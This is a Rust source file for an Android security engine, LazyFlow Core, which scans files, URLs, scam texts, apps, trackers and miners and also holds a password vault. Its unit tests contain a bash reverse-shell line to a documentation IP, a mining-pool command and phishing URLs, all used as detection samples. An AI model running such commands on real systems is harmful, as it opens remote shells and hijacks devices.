pub mod adblock;
pub mod app_audit;
pub mod archive;
pub mod feeds;
pub mod heuristics;
pub mod miner;
pub mod scam;
pub mod signatures;
pub mod trackers;
pub mod types;
pub mod vault;

use std::time::Instant;

use types::{fuse_verdict, AppAuditInput, EngineInfo, MinerTelemetryInput, ScanVerdict, TrustContext};

pub fn engine_info() -> EngineInfo {
    EngineInfo {
        name: "LazyFlow Core",
        version: env!("CARGO_PKG_VERSION"),
        rules_version: "2026.12.22-base",
        hash_signatures: signatures::KNOWN_BAD_HASHES.len(),
        byte_patterns: signatures::BYTE_PATTERNS.len(),
        mining_pools: miner::MINING_POOL_DOMAINS.len(),
        scam_domains: scam::SCAM_DOMAINS.len() + scam::IP_LOGGER_DOMAINS.len(),
        ad_sponsor_domains: adblock::AD_DOMAINS.len() + adblock::SPONSOR_DOMAINS.len() + adblock::PRIVACY_TRACKER_DOMAINS.len() + adblock::NSFW_DOMAINS.len(),
        mode: "offline_non_destructive",
    }
}

pub fn scan_bytes(target: &str, bytes: &[u8], allowlisted: bool) -> ScanVerdict {
    let start = Instant::now();
    let sha256 = signatures::sha256_hex(bytes);
    let trust = TrustContext {
        is_allowlisted: allowlisted,
        note: if allowlisted {
            "User allowlisted".into()
        } else {
            "Local static scan".into()
        },
        ..Default::default()
    };

    if allowlisted {
        return fuse_verdict(
            target.to_string(),
            Some(sha256),
            Vec::new(),
            trust,
            false,
            start.elapsed().as_micros() as u64,
        );
    }

    let mut signals = Vec::new();
    let mut exact = false;

    if let Some(hit) = signatures::check_hash(&sha256) {
        exact = true;
        signals.push(hit);
    }

    signals.extend(signatures::scan_byte_patterns(bytes));
    signals.extend(heuristics::analyze_file_heuristics(target, bytes));
    if archive::is_zip_or_apk(target, bytes) {
        for sig in archive::scan_archive_bytes(target, bytes) {
            if sig.rule_id == "LF-HASH-0001" {
                exact = true;
            }
            if !signals.iter().any(|s| s.rule_id == sig.rule_id) {
                signals.push(sig);
            }
        }
    }

    fuse_verdict(
        target.to_string(),
        Some(sha256),
        signals,
        trust,
        exact,
        start.elapsed().as_micros() as u64,
    )
}

pub fn scan_file_path(path: &str, allowlisted: bool) -> ScanVerdict {
    let start = Instant::now();
    match std::fs::read(path) {
        Ok(bytes) => scan_bytes(path, &bytes, allowlisted),
        Err(err) => ScanVerdict {
            target: path.to_string(),
            sha256: None,
            level: types::VerdictLevel::Info,
            score: 0.0,
            threat_type: "Unreadable".into(),
            layers_checked: 0,
            summary: format!("Could not read file safely: {err}"),
            signals: Vec::new(),
            trust: TrustContext::default(),
            recommended_action: "none".into(),
            latency_us: start.elapsed().as_micros() as u64,
        },
    }
}

pub fn audit_app_json(json: &str) -> Result<ScanVerdict, String> {
    let input: AppAuditInput = serde_json::from_str(json).map_err(|e| e.to_string())?;
    Ok(app_audit::audit_android_app(&input))
}

pub fn evaluate_miner_json(json: &str) -> Result<ScanVerdict, String> {
    let input: MinerTelemetryInput = serde_json::from_str(json).map_err(|e| e.to_string())?;
    Ok(miner::evaluate_miner_telemetry(&input))
}

// ---------- Android JNI Exports ----------
#[cfg(target_os = "android")]
mod android_jni {
    use jni::objects::{JByteArray, JClass, JString};
    use jni::sys::{jboolean, jstring, JNI_TRUE};
    use jni::JNIEnv;

    fn to_jstring(env: &mut JNIEnv, value: String) -> jstring {
        env.new_string(value)
            .map(|s| s.into_raw())
            .unwrap_or(std::ptr::null_mut())
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeEngineInfo(
        mut env: JNIEnv,
        _cls: JClass,
    ) -> jstring {
        let json = serde_json::to_string(&crate::engine_info()).unwrap_or_else(|_| "{}".into());
        to_jstring(&mut env, json)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeScanBytes(
        mut env: JNIEnv,
        _cls: JClass,
        target: JString,
        data: JByteArray,
        allowlisted: jboolean,
    ) -> jstring {
        let target_str: String = env.get_string(&target).map(|s| s.into()).unwrap_or_default();
        let bytes = env.convert_byte_array(data).unwrap_or_default();
        let verdict = crate::scan_bytes(&target_str, &bytes, allowlisted == JNI_TRUE);
        let json = serde_json::to_string(&verdict).unwrap_or_else(|_| "{}".into());
        to_jstring(&mut env, json)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeScanFile(
        mut env: JNIEnv,
        _cls: JClass,
        path: JString,
        allowlisted: jboolean,
    ) -> jstring {
        let path_str: String = env.get_string(&path).map(|s| s.into()).unwrap_or_default();
        let verdict = crate::scan_file_path(&path_str, allowlisted == JNI_TRUE);
        let json = serde_json::to_string(&verdict).unwrap_or_else(|_| "{}".into());
        to_jstring(&mut env, json)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeAuditAppJson(
        mut env: JNIEnv,
        _cls: JClass,
        json_input: JString,
    ) -> jstring {
        let raw: String = env.get_string(&json_input).map(|s| s.into()).unwrap_or_default();
        let out = match crate::audit_app_json(&raw) {
            Ok(v) => serde_json::to_string(&v).unwrap_or_else(|_| "{}".into()),
            Err(e) => format!(r#"{{"error":"{}"}}"#, e.replace('"', "'")),
        };
        to_jstring(&mut env, out)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeCheckUrl(
        mut env: JNIEnv,
        _cls: JClass,
        url: JString,
    ) -> jstring {
        let raw: String = env.get_string(&url).map(|s| s.into()).unwrap_or_default();
        let verdict = crate::scam::analyze_url(&raw);
        let json = serde_json::to_string(&verdict).unwrap_or_else(|_| "{}".into());
        to_jstring(&mut env, json)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeCheckText(
        mut env: JNIEnv,
        _cls: JClass,
        text: JString,
    ) -> jstring {
        let raw: String = env.get_string(&text).map(|s| s.into()).unwrap_or_default();
        let verdict = crate::scam::analyze_scam_text(&raw);
        let json = serde_json::to_string(&verdict).unwrap_or_else(|_| "{}".into());
        to_jstring(&mut env, json)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeCheckDnsHost(
        mut env: JNIEnv,
        _cls: JClass,
        host: JString,
    ) -> jstring {
        let raw: String = env.get_string(&host).map(|s| s.into()).unwrap_or_default();
        let out = match crate::scam::check_domain_blocklist(&raw) {
            Some(sig) => serde_json::to_string(&sig).unwrap_or_default(),
            None => String::new(),
        };
        to_jstring(&mut env, out)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeCheckAdOrSponsorHost(
        mut env: JNIEnv,
        _cls: JClass,
        host: JString,
    ) -> jstring {
        let raw: String = env.get_string(&host).map(|s| s.into()).unwrap_or_default();
        let out = match crate::adblock::check_ad_or_sponsor_domain(&raw) {
            Some(sig) => serde_json::to_string(&sig).unwrap_or_default(),
            None => String::new(),
        };
        to_jstring(&mut env, out)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeCheckPrivacyTrackerHost(
        mut env: JNIEnv,
        _cls: JClass,
        host: JString,
    ) -> jstring {
        let raw: String = env.get_string(&host).map(|s| s.into()).unwrap_or_default();
        let out = match crate::adblock::check_privacy_tracker_domain(&raw) {
            Some(sig) => serde_json::to_string(&sig).unwrap_or_default(),
            None => String::new(),
        };
        to_jstring(&mut env, out)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeCheckNsfwHost(
        mut env: JNIEnv,
        _cls: JClass,
        host: JString,
    ) -> jstring {
        let raw: String = env.get_string(&host).map(|s| s.into()).unwrap_or_default();
        let out = match crate::adblock::check_nsfw_domain(&raw) {
            Some(sig) => serde_json::to_string(&sig).unwrap_or_default(),
            None => String::new(),
        };
        to_jstring(&mut env, out)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeLoadFeedDir(
        mut env: JNIEnv,
        _cls: JClass,
        dir: JString,
    ) -> jstring {
        let dir_str: String = env.get_string(&dir).map(|s| s.into()).unwrap_or_default();
        let out = match crate::feeds::load_feeds_from_dir(&dir_str) {
            Ok(st) => serde_json::to_string(&st).unwrap_or_else(|_| "{}".into()),
            Err(e) => format!(r#"{{"error":"{}"}}"#, e.replace('"', "'")),
        };
        to_jstring(&mut env, out)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeFeedStats(
        mut env: JNIEnv,
        _cls: JClass,
    ) -> jstring {
        let json = serde_json::to_string(&crate::feeds::feed_stats()).unwrap_or_else(|_| "{}".into());
        to_jstring(&mut env, json)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeScanApkTrackers(
        mut env: JNIEnv,
        _cls: JClass,
        apk_path: JString,
    ) -> jstring {
        let path_str: String = env.get_string(&apk_path).map(|s| s.into()).unwrap_or_default();
        let hits = crate::trackers::scan_apk_path_for_trackers(&path_str);
        let json = serde_json::to_string(&hits).unwrap_or_else(|_| "[]".into());
        to_jstring(&mut env, json)
    }

    // ---------- Password Vault JNI Exports ----------
    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeVault_nativeSealVault(
        mut env: JNIEnv,
        _cls: JClass,
        vault_json: JString,
        passphrase: JString,
    ) -> jstring {
        let json: String = env.get_string(&vault_json).map(|s| s.into()).unwrap_or_default();
        let pass: String = env.get_string(&passphrase).map(|s| s.into()).unwrap_or_default();
        let out = match crate::vault::seal_vault(&json, &pass) {
            Ok(bytes) => format!(r#"{{"ok":true,"hex":"{}"}}"#, hex::encode(bytes)),
            Err(e) => format!(r#"{{"ok":false,"error":"{}"}}"#, e.replace('"', "'")),
        };
        to_jstring(&mut env, out)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeVault_nativeUnlockVault(
        mut env: JNIEnv,
        _cls: JClass,
        envelope_hex: JString,
        passphrase: JString,
    ) -> jstring {
        let hex_str: String = env.get_string(&envelope_hex).map(|s| s.into()).unwrap_or_default();
        let pass: String = env.get_string(&passphrase).map(|s| s.into()).unwrap_or_default();
        let out = match hex::decode(hex_str.trim())
            .map_err(|_| "Corrupted vault encoding.".to_string())
            .and_then(|bytes| crate::vault::unlock_vault(&bytes, &pass))
        {
            Ok(json) => {
                let escaped = serde_json::to_string(&json).unwrap_or_else(|_| "\"\"".into());
                format!(r#"{{"ok":true,"data":{escaped}}}"#)
            }
            Err(e) => format!(r#"{{"ok":false,"error":"{}"}}"#, e.replace('"', "'")),
        };
        to_jstring(&mut env, out)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeVault_nativeGeneratePassword(
        mut env: JNIEnv,
        _cls: JClass,
        length: jni::sys::jint,
        upper: jboolean,
        lower: jboolean,
        digits: jboolean,
        symbols: jboolean,
    ) -> jstring {
        let pw = crate::vault::generate_password(
            length.max(8) as usize,
            upper == JNI_TRUE,
            lower == JNI_TRUE,
            digits == JNI_TRUE,
            symbols == JNI_TRUE,
        );
        to_jstring(&mut env, pw)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeVault_nativeGeneratePassphrase(
        mut env: JNIEnv,
        _cls: JClass,
        words: jni::sys::jint,
        separator: JString,
    ) -> jstring {
        let sep: String = env.get_string(&separator).map(|s| s.into()).unwrap_or_else(|_| "-".into());
        to_jstring(&mut env, crate::vault::generate_passphrase(words.max(3) as usize, &sep))
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeVault_nativeComputeTotp(
        mut env: JNIEnv,
        _cls: JClass,
        secret: JString,
        unix_secs: jni::sys::jlong,
    ) -> jstring {
        let raw: String = env.get_string(&secret).map(|s| s.into()).unwrap_or_default();
        let out = match crate::vault::compute_totp(&raw, unix_secs.max(0) as u64) {
            Ok(t) => serde_json::to_string(&t).unwrap_or_else(|_| "{}".into()),
            Err(e) => format!(r#"{{"error":"{}"}}"#, e.replace('"', "'")),
        };
        to_jstring(&mut env, out)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeVault_nativeAuditVault(
        mut env: JNIEnv,
        _cls: JClass,
        vault_json: JString,
    ) -> jstring {
        let raw: String = env.get_string(&vault_json).map(|s| s.into()).unwrap_or_default();
        let out = match crate::vault::audit_vault(&raw) {
            Ok(r) => serde_json::to_string(&r).unwrap_or_else(|_| "{}".into()),
            Err(e) => format!(r#"{{"error":"{}"}}"#, e.replace('"', "'")),
        };
        to_jstring(&mut env, out)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeVault_nativeHibpHash(
        mut env: JNIEnv,
        _cls: JClass,
        password: JString,
    ) -> jstring {
        let raw: String = env.get_string(&password).map(|s| s.into()).unwrap_or_default();
        let (prefix, suffix) = crate::vault::hibp_sha1_split(&raw);
        let out = format!(r#"{{"prefix":"{prefix}","suffix":"{suffix}"}}"#);
        to_jstring(&mut env, out)
    }

    #[no_mangle]
    pub extern "system" fn Java_com_lazyflow_security_core_NativeEngine_nativeEvaluateMinerJson(
        mut env: JNIEnv,
        _cls: JClass,
        json_input: JString,
    ) -> jstring {
        let raw: String = env.get_string(&json_input).map(|s| s.into()).unwrap_or_default();
        let out = match crate::evaluate_miner_json(&raw) {
            Ok(v) => serde_json::to_string(&v).unwrap_or_else(|_| "{}".into()),
            Err(e) => format!(r#"{{"error":"{}"}}"#, e.replace('"', "'")),
        };
        to_jstring(&mut env, out)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::types::VerdictLevel;

    #[test]
    fn detects_eicar_test_file() {
        let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        let v = scan_bytes("eicar.com", eicar, false);
        assert_eq!(v.level, VerdictLevel::HighRisk);
        assert!(v.signals.iter().any(|s| s.rule_id == "LF-HASH-0001"));
    }

    #[test]
    fn respects_allowlist_for_legitimate_files() {
        let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        let v = scan_bytes("eicar.com", eicar, true);
        assert_eq!(v.level, VerdictLevel::Clean);
        assert!(v.trust.is_allowlisted);
    }

    #[test]
    fn clean_text_stays_clean() {
        let v = scan_bytes("notes.txt", b"Grocery list: milk, bread, coffee.", false);
        assert_eq!(v.level, VerdictLevel::Clean);
        assert_eq!(v.score, 0.0);
    }

    #[test]
    fn detects_double_extension_disguise() {
        let v = scan_bytes("invoice.pdf.apk", b"PK\x03\x04dummy", false);
        assert!(v.level >= VerdictLevel::Caution);
        assert!(v.signals.iter().any(|s| s.rule_id == "LF-HEU-0001"));
    }

    #[test]
    fn detects_stratum_miner_pattern() {
        let v = scan_bytes(
            "run.sh",
            b"#!/bin/sh\n./worker stratum+tcp://pool.supportxmr.com:3333 --donate-level 1\n",
            false,
        );
        assert_eq!(v.level, VerdictLevel::HighRisk);
        assert!(v.signals.iter().any(|s| s.rule_id == "LF-MNR-0001"));
    }

    #[test]
    fn legitimate_play_store_app_stays_clean_or_info() {
        let app = AppAuditInput {
            package_name: "com.whatsapp".into(),
            app_label: "WhatsApp".into(),
            installer_package: Some("com.android.vending".into()),
            is_system_app: false,
            is_updated_system_app: false,
            is_debuggable: false,
            has_launcher_icon: true,
            permissions: vec!["android.permission.CAMERA".into(), "android.permission.INTERNET".into()],
            allowlisted: false,
            app_category: None,
        };
        let v = app_audit::audit_android_app(&app);
        assert_eq!(v.level, VerdictLevel::Clean);
    }

    #[test]
    fn flags_sideloaded_stalkerware_combo() {
        let app = AppAuditInput {
            package_name: "com.fake.system.update".into(),
            app_label: "System Service".into(),
            installer_package: None,
            is_system_app: false,
            is_updated_system_app: false,
            is_debuggable: false,
            has_launcher_icon: false,
            permissions: vec![
                "android.permission.READ_SMS".into(),
                "android.permission.READ_CALL_LOG".into(),
                "android.permission.BIND_NOTIFICATION_LISTENER_SERVICE".into(),
                "android.permission.INTERNET".into(),
            ],
            allowlisted: false,
            app_category: None,
        };
        let v = app_audit::audit_android_app(&app);
        assert_eq!(v.level, VerdictLevel::HighRisk);
    }

    #[test]
    fn detects_phishing_url_and_mining_pool() {
        let phish = scam::analyze_url("https://xn--pple-43d.com/verify-account");
        assert!(phish.level >= VerdictLevel::Caution);

        let pool = scam::check_domain_blocklist("pool.supportxmr.com");
        assert!(pool.is_some());
    }

    #[test]
    fn detects_scam_sms_text() {
        let v = scam::analyze_scam_text("Urgent: your account suspended, send me your OTP and seed phrase now!");
        assert_eq!(v.level, VerdictLevel::HighRisk);
    }

    #[test]
    fn vault_seal_unlock_and_tamper_reject() {
        let json = r#"{"entries":[{"id":"1","title":"GitHub","url":"https://github.com","username":"me","password":"Correct!Horse99"}]}"#;
        let mut sealed = vault::seal_vault(json, "master-key-1234").unwrap();
        let opened = vault::unlock_vault(&sealed, "master-key-1234").unwrap();
        assert_eq!(opened, json);
        assert!(vault::unlock_vault(&sealed, "wrong-pass").is_err());
        let last = sealed.len() - 1;
        sealed[last] ^= 0xFF;
        assert!(vault::unlock_vault(&sealed, "master-key-1234").is_err());
    }

    #[test]
    fn vault_totp_generator_checkup_and_hibp() {
        // RFC 6238-style Base32 secret "JBSWY3DPEHPK3PXP"
        let t = vault::compute_totp("JBSWY3DPEHPK3PXP", 1700000000).unwrap();
        assert_eq!(t.code.len(), 6);
        assert!(t.remaining_secs >= 1 && t.remaining_secs <= 30);

        let pw = vault::generate_password(18, true, true, true, true);
        assert_eq!(pw.len(), 18);
        assert!(vault::password_strength_score(&pw) >= 75);

        let (p, s) = vault::hibp_sha1_split("password");
        assert_eq!(p, "5BAA6");
        assert_eq!(s.len(), 35);

        let report = vault::audit_vault(
            r#"{"entries":[
                {"id":"1","title":"A","url":"","username":"a","password":"password","entry_type":"password"},
                {"id":"2","title":"B","url":"","username":"b","password":"password","entry_type":"password"}
            ]}"#,
        ).unwrap();
        assert_eq!(report.weak_count, 2);
        assert_eq!(report.reused_count, 2);
    }

    #[test]
    fn scans_eicar_inside_zip_archive() {
        use std::io::Write;
        let mut cursor = std::io::Cursor::new(Vec::new());
        {
            let mut z = zip::ZipWriter::new(&mut cursor);
            let opts = zip::write::FileOptions::default();
            z.start_file("assets/eicar.sh", opts).unwrap();
            z.write_all(b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*").unwrap();
            z.finish().unwrap();
        }
        let zip_bytes = cursor.into_inner();
        let v = scan_bytes("sample.apk", &zip_bytes, false);
        assert_eq!(v.level, VerdictLevel::HighRisk);
        assert!(v.signals.iter().any(|s| s.rule_id == "LF-HASH-0001"));
    }

    #[test]
    fn loads_dynamic_hosts_and_plain_feeds() {
        let dir = std::env::temp_dir().join("lazyflow_feed_test");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("phishing.txt"),
            "# comment\n0.0.0.0 evil-phish-feed.example\n||scam-mirror.example^\n",
        )
        .unwrap();
        let stats = feeds::load_feeds_from_dir(dir.to_str().unwrap()).unwrap();
        assert_eq!(stats.phishing, 2);
        assert!(scam::check_domain_blocklist("sub.evil-phish-feed.example").is_some());
        assert!(scam::check_domain_blocklist("scam-mirror.example").is_some());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn blocks_ip_loggers_and_nsfw_domains() {
        let grab = scam::analyze_url("https://grabify.link/ABC123");
        assert_eq!(grab.level, VerdictLevel::HighRisk);
        assert!(grab.signals.iter().any(|s| s.rule_id == "LF-IPL-0001"));
        assert!(adblock::check_nsfw_domain("pornhub.com").is_some());
    }

    #[test]
    fn detects_advanced_phishing_and_reverse_shell() {
        let data_uri = scam::analyze_url("data:text/html,<form>login</form>");
        assert!(data_uri.signals.iter().any(|s| s.rule_id == "LF-SCM-0013"));
        let rev = scan_bytes("drop.sh", b"bash -i >& /dev/tcp/198.51.100.1/4444 0>&1", false);
        assert!(rev.signals.iter().any(|s| s.rule_id == "LF-MAL-0002"));
    }

    #[test]
    fn detects_typosquatting_and_privacy_trackers() {
        let typo = scam::analyze_url("https://paypa1.com/login");
        assert!(typo.level >= VerdictLevel::Caution);
        assert!(typo.signals.iter().any(|s| s.rule_id == "LF-SCM-0010"));
        assert!(adblock::check_privacy_tracker_domain("app-measurement.com").is_some());
    }

    #[test]
    fn blocks_ad_and_sponsor_domains() {
        assert!(adblock::check_ad_or_sponsor_domain("pagead2.googlesyndication.com").is_some());
        assert!(adblock::check_ad_or_sponsor_domain("popads.net").is_some());
        assert!(adblock::check_ad_or_sponsor_domain("wikipedia.org").is_none());
    }

    #[test]
    fn miner_telemetry_ignores_normal_active_gaming() {
        let v = miner::evaluate_miner_telemetry(&MinerTelemetryInput {
            cpu_percent: 82.0,
            battery_temp_c: 40.0,
            is_charging: false,
            screen_on: true,
            matched_pool_domains: vec![],
            active_foreground_app: Some("com.example.game".into()),
        });
        assert_eq!(v.level, VerdictLevel::Clean);
    }

    #[test]
    fn detects_stalkerware_spyware_and_permission_anomalies() {
        let stalker = app_audit::audit_android_app(&AppAuditInput {
            package_name: "com.hidden.mspy.agent".into(),
            app_label: "System Update".into(),
            installer_package: None,
            is_system_app: false,
            is_updated_system_app: false,
            is_debuggable: false,
            has_launcher_icon: false,
            permissions: vec![
                "android.permission.ACCESS_BACKGROUND_LOCATION".into(),
                "android.permission.READ_SMS".into(),
                "android.permission.INTERNET".into(),
            ],
            allowlisted: false,
            app_category: None,
        });
        assert_eq!(stalker.level, VerdictLevel::HighRisk);
        assert!(stalker.signals.iter().any(|s| s.category == types::ThreatCategory::Stalkerware));

        let torch = app_audit::audit_android_app(&AppAuditInput {
            package_name: "com.example.brighttorch".into(),
            app_label: "Bright Flashlight".into(),
            installer_package: Some("com.android.vending".into()),
            is_system_app: false,
            is_updated_system_app: false,
            is_debuggable: false,
            has_launcher_icon: true,
            permissions: vec![
                "android.permission.READ_SMS".into(),
                "android.permission.RECORD_AUDIO".into(),
                "android.permission.READ_CONTACTS".into(),
            ],
            allowlisted: false,
            app_category: None,
        });
        assert!(torch.signals.iter().any(|s| s.category == types::ThreatCategory::PermissionAnomaly));
    }

    #[test]
    fn keeps_legitimate_whatsapp_and_talkback_clean() {
        let wa = app_audit::audit_android_app(&AppAuditInput {
            package_name: "com.whatsapp".into(),
            app_label: "WhatsApp".into(),
            installer_package: Some("com.android.vending".into()),
            is_system_app: false,
            is_updated_system_app: false,
            is_debuggable: false,
            has_launcher_icon: true,
            permissions: vec![
                "android.permission.READ_CONTACTS".into(),
                "android.permission.RECORD_AUDIO".into(),
                "android.permission.CAMERA".into(),
                "android.permission.INTERNET".into(),
                "android.permission.ACCESS_FINE_LOCATION".into(),
            ],
            allowlisted: false,
            app_category: Some("social".into()),
        });
        assert_eq!(wa.level, VerdictLevel::Clean);

        let tb = app_audit::audit_android_app(&AppAuditInput {
            package_name: "com.google.android.marvin.talkback".into(),
            app_label: "Android Accessibility Suite".into(),
            installer_package: Some("com.android.vending".into()),
            is_system_app: true,
            is_updated_system_app: true,
            is_debuggable: false,
            has_launcher_icon: false,
            permissions: vec![
                "android.permission.BIND_ACCESSIBILITY_SERVICE".into(),
                "android.permission.SYSTEM_ALERT_WINDOW".into(),
            ],
            allowlisted: false,
            app_category: None,
        });
        assert_eq!(tb.level, VerdictLevel::Clean);
    }

    #[test]
    fn detects_tracker_sdks_inside_apk_dex() {
        use std::io::Write;
        let mut cursor = std::io::Cursor::new(Vec::new());
        {
            let mut z = zip::ZipWriter::new(&mut cursor);
            let opts = zip::write::FileOptions::default();
            z.start_file("classes.dex", opts).unwrap();
            z.write_all(b"dex\n035\0Lcom/adjust/sdk/Adjust;Lcom/google/firebase/analytics/FirebaseAnalytics;").unwrap();
            z.finish().unwrap();
        }
        let hits = trackers::scan_apk_bytes_for_trackers(&cursor.into_inner());
        assert_eq!(hits.len(), 2);
        assert!(hits.iter().any(|h| h.name == "Adjust"));
        assert!(hits.iter().any(|h| h.name == "Google Firebase Analytics"));
    }
}
